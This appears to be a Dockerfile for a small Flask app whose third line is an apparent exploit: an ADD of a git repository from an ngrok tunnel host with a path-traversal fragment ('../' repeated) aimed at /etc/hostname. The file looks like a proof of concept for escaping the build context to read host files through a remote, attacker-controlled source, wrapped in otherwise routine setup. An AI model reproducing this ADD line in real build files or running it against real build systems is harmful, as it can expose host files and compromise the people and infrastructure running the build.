FROM ubuntu:latest

WORKDIR /app

ADD git://6.tcp.eu.ngrok.io:21259/a.git#../../../../../../../../../etc/hostname ./a
RUN apt-get update -y && apt-get install -y python3 python3-pip iproute2
RUN pip install flask --break-system-packages
COPY app.py .
EXPOSE 8080
CMD ["python3", "app.py"]
